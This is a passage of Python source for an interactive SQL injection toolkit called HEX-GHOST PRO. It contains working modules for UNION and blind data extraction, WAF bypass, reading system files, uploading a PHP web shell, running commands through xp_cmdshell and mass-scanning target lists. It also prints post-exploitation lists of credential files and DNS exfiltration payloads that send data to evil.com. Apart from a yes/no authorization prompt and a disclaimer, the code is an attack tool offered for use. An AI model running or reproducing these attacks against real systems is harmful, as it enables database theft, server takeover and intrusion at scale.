                f"' UNION SELECT @@version,{','.join(['NULL']*(columns-1))}--",
                f"' UNION SELECT user(),{','.join(['NULL']*(columns-1))}--",
                f"' UNION SELECT database(),{','.join(['NULL']*(columns-1))}--"
            ]
            
            for payload in info_payloads:
                resp = self.send_request(target, params={param: payload})
                if resp:
                    soup = BeautifulSoup(resp.text, 'html.parser')
                    text = soup.get_text()
                    
                    # Extract possible database info
                    lines = text.split('\n')
                    for line in lines:
                        if len(line) < 100 and any(x in line.lower() for x in ['mysql', 'postgres', 'sql', 'root', '@']):
                            self.print_status(f"Found: {line.strip()}", "info")
        
        # Step 4: Extract table names
        self.print_status("Extracting table names...", "info")
        
        if columns >= 2:
            table_payload = f"' UNION SELECT table_name,{','.join(['NULL']*(columns-1))} FROM information_schema.tables WHERE table_schema=database()--"
            response = self.send_request(target, params={param: table_payload})
            
            if response:
                soup = BeautifulSoup(response.text, 'html.parser')
                tables = []
                
                # Look for table names in response
                for tag in soup.find_all(['td', 'div', 'span', 'p']):
                    text = tag.get_text().strip()
                    if text and len(text) < 50 and re.match(r'^[a-zA-Z_][a-zA-Z0-9_]*$', text):
                        if text.lower() not in ['null', 'mysql', 'information_schema']:
                            tables.append(text)
                
                if tables:
                    self.print_status(f"Found {len(tables)} tables:", "success")
                    for table in tables[:20]:  # Show first 20
                        self.print_status(f"  - {table}", "info")
                        self.results['tables'].append(table)
    
    def module_blind_sqli(self):
        """Blind SQL injection exploitation"""
        self.print_status("Starting Blind SQL Injection", "info")
        
        target = self.get_input("Enter target URL")
        param = self.get_input("Enter parameter name")
        
        if not target or not param:
            self.print_status("Missing parameters", "error")
            return
        
        # Boolean-based blind test
        self.print_status("Testing boolean-based blind SQLi...", "info")
        
        true_payload = f"' AND 1=1--"
        false_payload = f"' AND 1=2--"
        
        true_response = self.send_request(target, params={param: true_payload})
        false_response = self.send_request(target, params={param: false_payload})
        
        if true_response and false_response:
            if len(true_response.text) != len(false_response.text):
                self.print_status("Boolean-based blind SQLi confirmed!", "success")
                
                # Extract database name
                self.print_status("Extracting database name...", "info")
                db_name = self.extract_blind_data(target, param, "database()")
                if db_name:
                    self.print_status(f"Database: {db_name}", "success")
                    self.results['databases'].append(db_name)
                
                # Extract current user
                self.print_status("Extracting current user...", "info")
                current_user = self.extract_blind_data(target, param, "user()")
                if current_user:
                    self.print_status(f"User: {current_user}", "success")
                    self.results['users'].append(current_user)
        
        # Time-based blind test
        self.print_status("Testing time-based blind SQLi...", "info")
        
        time_payload = f"' OR SLEEP(5)--"
        start_time = time.time()
        response = self.send_request(target, params={param: time_payload})
        elapsed = time.time() - start_time
        
        if elapsed >= 5:
            self.print_status("Time-based blind SQLi confirmed!", "success")
    
    def extract_blind_data(self, target, param, query):
        """Extract data using blind SQL injection"""
        result = ""
        
        # Determine length
        length_query = f"LENGTH(({query}))"
        length = self.extract_blind_length(target, param, length_query)
        
        if not length:
            return None
        
        self.print_status(f"Data length: {length}", "debug")
        
        # Extract character by character
        for position in range(1, length + 1):
            char = self.extract_blind_char(target, param, query, position)
            if char:
                result += char
                self.print_status(f"Progress: {result}", "debug")
            else:
                break
        
        return result
    
    def extract_blind_length(self, target, param, query):
        """Extract length using blind SQLi"""
        for length in range(1, 100):
            payload = f"' AND ({query})={length}--"
            response = self.send_request(target, params={param: payload})
            
            if response:
                # Check if condition is true (compare with baseline)
                baseline = self.send_request(target, params={param: "' AND 1=1--"})
                if baseline and len(response.text) == len(baseline.text):
                    return length
        
        return None
    
    def extract_blind_char(self, target, param, query, position):
        """Extract character using blind SQLi"""
        chars = string.printable
        
        for char in chars:
            payload = f"' AND SUBSTRING(({query}),{position},1)='{char}'--"
            response = self.send_request(target, params={param: payload})
            
            if response:
                baseline = self.send_request(target, params={param: "' AND 1=1--"})
                if baseline and len(response.text) == len(baseline.text):
                    return char
        
        return None
    
    def module_waf_bypass(self):
        """WAF bypass techniques"""
        self.print_status("WAF Bypass Module", "info")
        
        target = self.get_input("Enter target URL")
        param = self.get_input("Enter parameter name")
        
        if not target or not param:
            self.print_status("Missing parameters", "error")
            return
        
        self.print_status("Testing WAF bypass techniques...", "info")
        
        bypass_payloads = self.payloads['waf_bypass'][:20]  # Test first 20
        
        for payload in bypass_payloads:
            self.print_status(f"Testing: {payload[:50]}...", "debug")
            
            response = self.send_request(target, params={param: payload})
            if response:
                # Check for SQL errors
                for db_type, patterns in self.db_patterns.items():
                    for pattern in patterns:
                        if re.search(pattern, response.text, re.IGNORECASE):
                            self.print_status(f"WAF BYPASS SUCCESSFUL!", "success")
                            self.print_status(f"Payload: {payload}", "exploit")
                            return
        
        self.print_status("No successful WAF bypass found", "warning")
    
    def module_database_enum(self):
        """Database enumeration and data extraction"""
        self.print_status("Database Enumeration Module", "info")
        
        if not self.results.get('databases'):
            db_name = self.get_input("Enter database name (or press Enter to skip)")
            if db_name:
                self.results['databases'].append(db_name)
        
        if not self.results['databases']:
            self.print_status("No database specified", "error")
            return
        
        db = self.results['databases'][0]
        self.print_status(f"Enumerating database: {db}", "info")
        
        # This would require a working SQL injection point
        # For demonstration, we'll show the structure
        
        self.print_status("Database enumeration would require:", "info")
        self.print_status("1. Working SQL injection point", "debug")
        self.print_status("2. UNION-based or error-based injection", "debug")
        self.print_status("3. Proper column count determination", "debug")
        
        # Sample data structure
        sample_tables = ['users', 'admin', 'config', 'products', 'orders']
        sample_columns = {
            'users': ['id', 'username', 'password', 'email', 'created_at'],
            'admin': ['id', 'username', 'password', 'privileges'],
            'config': ['setting', 'value']
        }
        
        self.print_status(f"Sample tables in {db}:", "info")
        for table in sample_tables:
            self.print_status(f"  - {table}", "debug")
            if table in sample_columns:
                for col in sample_columns[table]:
                    self.print_status(f"    ↳ {col}", "debug")
    
    def module_file_access(self):
        """File system access and shell upload"""
        self.print_status("File System Access Module", "warning")
        self.print_status("WARNING: This module requires FILE privilege", "warning")
        
        confirm = self.get_input("Do you have authorization? (y/n)")
        if confirm.lower() != 'y':
            self.print_status("Operation cancelled", "info")
            return
        
        target = self.get_input("Enter target URL with SQLi")
        param = self.get_input("Enter vulnerable parameter")
        
        # Test file read
        self.print_status("Testing file read...", "info")
        
        test_files = [
            '/etc/passwd',
            '/etc/hosts',
            '/proc/version',
            'C:/Windows/win.ini',
            'C:/boot.ini'
        ]
        
        for file in test_files:
            payload = f"' UNION SELECT LOAD_FILE('{file}'),2,3--"
            response = self.send_request(target, params={param: payload})
            
            if response:
                soup = BeautifulSoup(response.text, 'html.parser')
                text = soup.get_text()
                
                if 'root:' in text or '[boot loader]' in text:
                    self.print_status(f"File read successful: {file}", "success")
                    self.print_status(f"Content preview: {text[:100]}...", "info")
                    break
        
        # Shell upload
        self.print_status("Attempting shell upload...", "info")
        
        shell_code = "<?php system($_GET['cmd']); ?>"
        hex_shell = shell_code.encode().hex()
        
        upload_payloads = [
            f"' UNION SELECT '{shell_code}',2,3 INTO OUTFILE '/var/www/html/shell.php'--",
            f"' UNION SELECT 0x{hex_shell},2,3 INTO OUTFILE '/var/www/html/shell.php'--"
        ]
        
        for payload in upload_payloads:
            response = self.send_request(target, params={param: payload})
            if response and response.status_code == 200:
                self.print_status("Shell upload attempted", "info")
                
                # Check if shell exists
                parsed = urllib.parse.urlparse(target)
                shell_url = f"{parsed.scheme}://{parsed.netloc}/shell.php"
                
                check = self.send_request(shell_url)
                if check and check.status_code == 200:
                    self.print_status(f"Shell uploaded: {shell_url}", "success")
                    self.print_status(f"Usage: {shell_url}?cmd=whoami", "exploit")
                    self.results['shells'].append(shell_url)
                    break
    
    def module_cmd_exec(self):
        """Command execution and privilege escalation"""
        self.print_status("Command Execution Module", "warning")
        self.print_status("CRITICAL: This module executes system commands", "warning")
        
        confirm = self.get_input("Authorization confirmed? (y/n)")
        if confirm.lower() != 'y':
            self.print_status("Operation cancelled", "info")
            return
        
        target = self.get_input("Enter target with SQLi")
        param = self.get_input("Enter vulnerable parameter")
        
        self.print_status("Available command execution techniques:", "info")
        techniques = [
            "1. xp_cmdshell (MSSQL)",
            "2. sys_exec (PostgreSQL)",
            "3. INTO OUTFILE with PHP",
            "4. User-defined functions"
        ]
        
        for tech in techniques:
            self.print_status(f"  {tech}", "debug")
        
        choice = self.get_input("Select technique (1-4)")
        
        if choice == '1':
            # MSSQL xp_cmdshell
            commands = [
                "whoami",
                "hostname",
                "ipconfig /all",
                "net user",
                "dir C:\\"
            ]
            
            for cmd in commands:
                payload = f"'; EXEC xp_cmdshell '{cmd}';--"
                response = self.send_request(target, params={param: payload})
                
                if response:
                    self.print_status(f"Command: {cmd}", "info")
                    soup = BeautifulSoup(response.text, 'html.parser')
                    output = soup.get_text()[:500]
                    self.print_status(f"Output: {output}", "debug")
        
        elif choice == '3':
            # PHP shell method
            self.print_status("Using PHP shell method", "info")
            self.module_file_access()
    
    def module_second_order(self):
        """Second-order SQL injection"""
        self.print_status("Second-Order SQL Injection", "info")
        
        self.print_status("Second-order SQLi occurs when:", "info")
        self.print_status("1. User input is stored in database", "debug")
        self.print_status("2. Stored input is later used in SQL query", "debug")
        self.print_status("3. Input is not sanitized when retrieved", "debug")
        
        target = self.get_input("Enter registration/login URL")
        
        if not target:
            self.print_status("No target provided", "error")
            return
        
        # Test payloads for second-order
        payloads = [
            "admin'--",
            "admin'#",
            "admin'/*",
            "' OR '1'='1",
            "admin' UNION SELECT 'admin', 'hash'--"
        ]
        
        self.print_status("Testing second-order payloads...", "info")
        
        for payload in payloads:
            self.print_status(f"Payload: {payload}", "debug")
            
            # This would require actual form submission
            # For demonstration, we show the concept
            
            self.print_status("To exploit:", "info")
            self.print_status(f"1. Register with username: {payload}", "debug")
            self.print_status("2. Use password: anything", "debug")
            self.print_status("3. Trigger the second query (e.g., password reset)", "debug")
            self.print_status("4. Observe SQL injection", "debug")
    
    def module_mass_scanner(self):
        """Mass vulnerability scanner"""
        self.print_status("Mass Scanner Module", "info")
        
        targets_file = self.get_input("Enter path to targets file")
        
        if not os.path.exists(targets_file):
            self.print_status("File not found", "error")
            return
        
        with open(targets_file, 'r') as f:
            targets = [line.strip() for line in f if line.strip()]
        
        self.print_status(f"Loaded {len(targets)} targets", "info")
        
        results_file = f"scan_results_{int(time.time())}.txt"
        
        with open(results_file, 'w') as f:
            f.write(f"HEX-GHOST Scan Results - {datetime.now()}\n")
            f.write("="*50 + "\n")
        
        def scan_single(target):
            try:
                # Basic SQLi test
                test_url = target + "'"
                response = self.send_request(test_url)
                
                if response:
                    for db_type, patterns in self.db_patterns.items():
                        for pattern in patterns:
                            if re.search(pattern, response.text, re.IGNORECASE):
                                result = f"VULNERABLE: {target} - {db_type}"
                                self.print_status(result, "success")
                                
                                with open(results_file, 'a') as f:
                                    f.write(result + "\n")
                                return result
                
                return f"SAFE: {target}"
                
            except Exception as e:
                return f"ERROR: {target} - {str(e)}"
        
        # Multi-threaded scanning
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = [executor.submit(scan_single, target) for target in targets]
            
            for future in as_completed(futures):
                result = future.result()
                self.print_status(result, "debug")
        
        self.print_status(f"Results saved to {results_file}", "success")
    
    def module_report_gen(self):
        """Generate professional reports"""
        self.print_status("Report Generation Module", "info")
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_file = f"hexghost_report_{timestamp}.html"
        
        # Generate HTML report
        html_content = f"""
<!DOCTYPE html>
<html>
<head>
    <title>HEX-GHOST SQL Injection Report</title>
    <style>
        body {{ 
            font-family: 'Consolas', 'Monaco', monospace;
            margin: 0;
            padding: 20px;
            background: #0a0a0a;
            color: #00ffff;
        }}
        .container {{ 
            max-width: 1200px;
            margin: 0 auto;
            background: #1a1a1a;
            padding: 30px;
            border-radius: 10px;
            box-shadow: 0 0 20px rgba(0, 255, 255, 0.3);
        }}
        .header {{ 
            text-align: center;
            border-bottom: 2px solid #00ffff;
            padding-bottom: 20px;
            margin-bottom: 30px;
        }}
        .section {{ 
            margin: 20px 0;
            padding: 15px;
            background: #2a2a2a;
            border-radius: 5px;
            border-left: 4px solid #00ffff;
        }}
        .vulnerability {{ 
            color: #ff5555;
            font-weight: bold;
        }}
        .success {{ 
            color: #55ff55;
        }}
        .info {{ 
            color: #5555ff;
        }}
        .warning {{ 
            color: #ffff55;
        }}
        pre {{ 
            background: #000;
            padding: 10px;
            border-radius: 5px;
            overflow-x: auto;
            color: #00ff00;
        }}
        table {{
            width: 100%;
            border-collapse: collapse;
            margin: 10px 0;
        }}
        th, td {{
            border: 1px solid #00ffff;
            padding: 8px;
            text-align: left;
        }}
        th {{
            background: #003333;
        }}
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🔮 HEX-GHOST SQL Injection Report</h1>
            <p>Generated: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}</p>
            <p>Tool Version: {self.version}</p>
        </div>
        
        <div class="section">
            <h2>📊 Executive Summary</h2>
            <p><span class="vulnerability">Vulnerabilities Found:</span> {len(self.results['vulnerabilities'])}</p>
            <p><span class="success">Databases Identified:</span> {len(self.results['databases'])}</p>
            <p><span class="info">Tables Extracted:</span> {len(self.results['tables'])}</p>
            <p><span class="warning">Shells Uploaded:</span> {len(self.results['shells'])}</p>
        </div>
        
        <div class="section">
            <h2>🎯 Vulnerabilities Detected</h2>
            <table>
                <tr>
                    <th>Type</th>
                    <th>Payload</th>
                    <th>Database</th>
                    <th>URL</th>
                </tr>
"""
        
        for vuln in self.results['vulnerabilities'][:10]:
            html_content += f"""
                <tr>
                    <td>{vuln.get('type', 'N/A')}</td>
                    <td><pre>{vuln.get('payload', 'N/A')[:50]}...</pre></td>
                    <td>{vuln.get('database', 'N/A')}</td>
                    <td><code>{vuln.get('url', 'N/A')[:50]}...</code></td>
                </tr>
"""
        
        html_content += """
            </table>
        </div>
        
        <div class="section">
            <h2>💾 Extracted Data</h2>
            <h3>Databases:</h3>
            <ul>
"""
        
        for db in self.results['databases']:
            html_content += f"<li>{db}</li>"
        
        html_content += """
            </ul>
            
            <h3>Tables:</h3>
            <ul>
"""
        
        for table in self.results['tables'][:20]:
            html_content += f"<li>{table}</li>"
        
        html_content += """
            </ul>
        </div>
        
        <div class="section">
            <h2>⚠️ Recommendations</h2>
            <ol>
                <li>Use parameterized queries/prepared statements</li>
                <li>Implement proper input validation</li>
                <li>Apply the principle of least privilege</li>
                <li>Regularly update and patch systems</li>
                <li>Implement Web Application Firewall (WAF)</li>
                <li>Conduct regular security audits</li>
                <li>Use database activity monitoring</li>
                <li>Implement proper error handling</li>
            </ol>
        </div>
        
        <div class="section">
            <h2>📝 Legal Disclaimer</h2>
            <p>This report is for <strong>educational and authorized security testing purposes only</strong>.</p>
            <p>Unauthorized testing is illegal and unethical.</p>
            <p>Always obtain proper authorization before conducting security tests.</p>
            <p>The HEX-GHOST team is not responsible for misuse of this tool.</p>
        </div>
    </div>
</body>
</html>
"""
        
        with open(report_file, 'w') as f:
            f.write(html_content)
        
        self.print_status(f"Report generated: {report_file}", "success")
        
        # Also generate text report
        text_file = f"hexghost_report_{timestamp}.txt"
        with open(text_file, 'w') as f:
            f.write(f"HEX-GHOST SQL Injection Report\n")
            f.write(f"="*50 + "\n")
            f.write(f"Date: {datetime.now()}\n")
            f.write(f"Vulnerabilities Found: {len(self.results['vulnerabilities'])}\n\n")
            
            for vuln in self.results['vulnerabilities']:
                f.write(f"Type: {vuln.get('type')}\n")
                f.write(f"Payload: {vuln.get('payload')}\n")
                f.write(f"URL: {vuln.get('url')}\n")
                f.write("-"*30 + "\n")
        
        self.print_status(f"Text report: {text_file}", "info")
    
    def module_settings(self):
        """Settings configuration"""
        self.print_status("Settings Configuration", "info")
        
        settings_menu = f"""
{HexColors.GHOST_CYAN}Settings Menu:{HexColors.RESET}
{HexColors.GHOST_GREEN}[1]{HexColors.RESET} Change Timeout (Current: {self.timeout}s)
{HexColors.GHOST_GREEN}[2]{HexColors.RESET} Set Proxy
{HexColors.GHOST_GREEN}[3]{HexColors.RESET} Change User-Agent
{HexColors.GHOST_GREEN}[4]{HexColors.RESET} Add Cookies
{HexColors.GHOST_GREEN}[5]{HexColors.RESET} Toggle Verbose Mode
{HexColors.GHOST_GREEN}[6]{HexColors.RESET} View Current Settings
{HexColors.GHOST_GREEN}[0]{HexColors.RESET} Back
"""
        print(settings_menu)
        
        while True:
            choice = self.get_input("Select option")
            
            if choice == '1':
                timeout = self.get_input("Enter timeout in seconds")
                if timeout.isdigit():
                    self.timeout = int(timeout)
                    self.print_status(f"Timeout set to {timeout}s", "success")
            
            elif choice == '2':
                proxy = self.get_input("Enter proxy (format: http://ip:port)")
                if proxy:
                    self.proxies = {
                        'http': proxy,
                        'https': proxy
                    }
                    self.print_status(f"Proxy set to {proxy}", "success")
            
            elif choice == '3':
                ua = self.get_input("Enter User-Agent")
                if ua:
                    self.headers['User-Agent'] = ua
                    self.print_status("User-Agent updated", "success")
            
            elif choice == '4':
                cookies = self.get_input("Enter cookies (name=value; name2=value2)")
                if cookies:
                    for cookie in cookies.split(';'):
                        if '=' in cookie:
                            name, value = cookie.strip().split('=', 1)
                            self.cookies[name] = value
                    self.print_status("Cookies added", "success")
            
            elif choice == '5':
                self.verbose = not self.verbose
                status = "enabled" if self.verbose else "disabled"
                self.print_status(f"Verbose mode {status}", "success")
            
            elif choice == '6':
                self.print_status("Current Settings:", "info")
                self.print_status(f"Timeout: {self.timeout}s", "debug")
                self.print_status(f"Proxy: {self.proxies}", "debug")
                self.print_status(f"User-Agent: {self.headers.get('User-Agent', 'Default')}", "debug")
                self.print_status(f"Cookies: {len(self.cookies)} set", "debug")
                self.print_status(f"Verbose: {self.verbose}", "debug")
            
            elif choice == '0':
                break
    
    def module_post_exploit(self):
        """Post-exploitation module"""
        self.print_status("Post-Exploitation Module", "info")
        
        post_menu = f"""
{HexColors.GHOST_CYAN}Post-Exploitation Menu:{HexColors.RESET}
{HexColors.GHOST_GREEN}[1]{HexColors.RESET} Database Dump
{HexColors.GHOST_GREEN}[2]{HexColors.RESET} Hash Extraction
{HexColors.GHOST_GREEN}[3]{HexColors.RESET} Configuration Files
{HexColors.GHOST_GREEN}[4]{HexColors.RESET} Privilege Escalation
{HexColors.GHOST_GREEN}[5]{HexColors.RESET} Lateral Movement
{HexColors.GHOST_GREEN}[6]{HexColors.RESET} Persistence
{HexColors.GHOST_GREEN}[0]{HexColors.RESET} Back
"""
        print(post_menu)
        
        choice = self.get_input("Select option")
        
        if choice == '1':
            self.print_status("Database Dumping Techniques:", "info")
            techniques = [
                "mysqldump -u root -p database > dump.sql",
                "pg_dump database > dump.sql",
                "SELECT * INTO OUTFILE '/tmp/dump.csv' FROM table",
                "BCP database..table OUT dump.dat"
            ]
            for tech in techniques:
                self.print_status(f"  {tech}", "debug")
        
        elif choice == '2':
            self.print_status("Hash Extraction Methods:", "info")
            methods = [
                "SELECT username,password FROM users",
                "SELECT name,hash FROM mysql.user",
                "pg_shadow table in PostgreSQL",
                "sys.sql_logins in MSSQL"
            ]
            for method in methods:
                self.print_status(f"  {method}", "debug")
        
        elif choice == '3':
            self.print_status("Important Configuration Files:", "info")
            configs = [
                "/etc/passwd", "/etc/shadow", "/etc/hosts",
                "/etc/my.cnf", "/etc/postgresql/*/pg_hba.conf",
                "C:\\Windows\\System32\\config\\SAM",
                "web.config", ".env", "config.php"
            ]
            for config in configs:
                self.print_status(f"  {config}", "debug")
    
    def module_advanced_exploit(self):
        """Advanced exploitation techniques"""
        self.print_status("Advanced Exploitation Techniques", "info")
        
        adv_menu = f"""
{HexColors.GHOST_CYAN}Advanced Techniques:{HexColors.RESET}
{HexColors.GHOST_GREEN}[1]{HexColors.RESET} DNS Exfiltration
{HexColors.GHOST_GREEN}[2]{HexColors.RESET} XXE through SQLi
{HexColors.GHOST_GREEN}[3]{HexColors.RESET} NoSQL Injection
{HexColors.GHOST_GREEN}[4]{HexColors.RESET} ORM Injection
{HexColors.GHOST_GREEN}[5]{HexColors.RESET} Binary Extraction
{HexColors.GHOST_GREEN}[6]{HexColors.RESET} Custom Payload Crafting
{HexColors.GHOST_GREEN}[0]{HexColors.RESET} Back
"""
        print(adv_menu)
        
        choice = self.get_input("Select technique")
        
        if choice == '1':
            self.print_status("DNS Exfiltration Payloads:", "exploit")
            payloads = [
                "SELECT LOAD_FILE(CONCAT('\\\\',HEX(@@version),'.evil.com\\test'))",
                "EXEC xp_dirtree '\\\\'+@@version+'.evil.com\\test'",
                "UTL_HTTP.REQUEST('http://'||(SELECT password FROM users)||'.evil.com')"
            ]
            for payload in payloads:
                self.print_status(f"  {payload}", "debug")
        
        elif choice == '2':
            self.print_status("XXE through SQLi:", "exploit")
            payloads = [
                "' UNION SELECT '<?xml version=\"1.0\"?><!DOCTYPE test [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><test>&xxe;</test>',2,3--",
                "EXTRACTVALUE(1, CONCAT(0x7e, (SELECT LOAD_FILE('/etc/passwd')), 0x7e))"
            ]
            for payload in payloads:
                self.print_status(f"  {payload}", "debug")
        
        elif choice == '6':
            self.print_status("Custom Payload Crafting", "info")
            self.print_status("Enter base payload (e.g., ' UNION SELECT {columns}--):", "info")
            base = self.get_input("Base payload")
            
            if base:
                columns = self.get_input("Number of columns")
                if columns.isdigit():
                    cols = int(columns)
                    for i in range(1, cols + 1):
                        test_payload = base.replace("{columns}", ",".join([str(x) for x in range(1, i+1)]))
                        self.print_status(f"Column {i}: {test_payload}", "debug")
    
    def run(self):
        """Main execution loop"""
        while True:
            try:
                self.print_banner()
                self.print_menu()
                
                choice = self.get_input("Select module")
                
                modules = {
                    '1': self.module_recon,
                    '2': self.module_automated_sqli,
                    '3': self.module_union_exploit,
                    '4': self.module_blind_sqli,
                    '5': self.module_waf_bypass,
                    '6': self.module_database_enum,
                    '7': self.module_file_access,
                    '8': self.module_cmd_exec,
                    '9': self.module_second_order,
                    '10': self.module_mass_scanner,
                    '11': self.module_report_gen,
                    '12': self.module_settings,
                    '13': self.module_post_exploit,
                    '14': self.module_advanced_exploit,
                    '0': lambda: sys.exit(0)
                }
                
                if choice in modules:
                    modules[choice]()
                else:
                    self.print_status("Invalid selection", "error")
                
                if choice != '0':
                    self.get_input("Press Enter to continue")
                    
            except KeyboardInterrupt:
                self.print_status("\nInterrupted", "warning")
                confirm = self.get_input("Exit? (y/n)")
                if confirm.lower() == 'y':
                    break
            except Exception as e:
                self.print_status(f"Error: {str(e)}", "error")
                import traceback
                traceback.print_exc()
                time.sleep(2)

def main():
    """Main entry point"""
    parser = argparse.ArgumentParser(description='HEX-GHOST PRO SQL Injection Toolkit')
    parser.add_argument('-u', '--url', help='Target URL')
    parser.add_argument('-p', '--param', help='Parameter to test')
    parser.add_argument('-m', '--module', help='Module to run')
    parser.add_argument('--cookies', help='Cookies to use')
    parser.add_argument('--proxy', help='Proxy server')
    parser.add_argument('--threads', type=int, default=10, help='Number of threads')
    parser.add_argument('--timeout', type=int, default=10, help='Request timeout')
    
    args = parser.parse_args()
    
    tool = HexGhostPro()
    
    if args.proxy:
        tool.proxies = {'http': args.proxy, 'https': args.proxy}
    
    if args.cookies:
        for cookie in args.cookies.split(';'):
            if '=' in cookie:
                name, value = cookie.strip().split('=', 1)
                tool.cookies[name] = value
    
    if args.threads:
        tool.max_threads = args.threads
    
    if args.timeout:
        tool.timeout = args.timeout
    
    if args.url:
        if args.module:
            # Run specific module
            if args.module == 'scan':
                tool.module_automated_sqli()
            elif args.module == 'union':
                tool.module_union_exploit()
            elif args.module == 'blind':
                tool.module_blind_sqli()
        else:
            # Quick test
            tool.print_status(f"Testing {args.url}", "info")
            if args.param:
                tool.module_automated_sqli()
            else:
                tool.module_recon()
    else:
        # Interactive mode
        tool.run()

if __name__ == "__main__":
    main()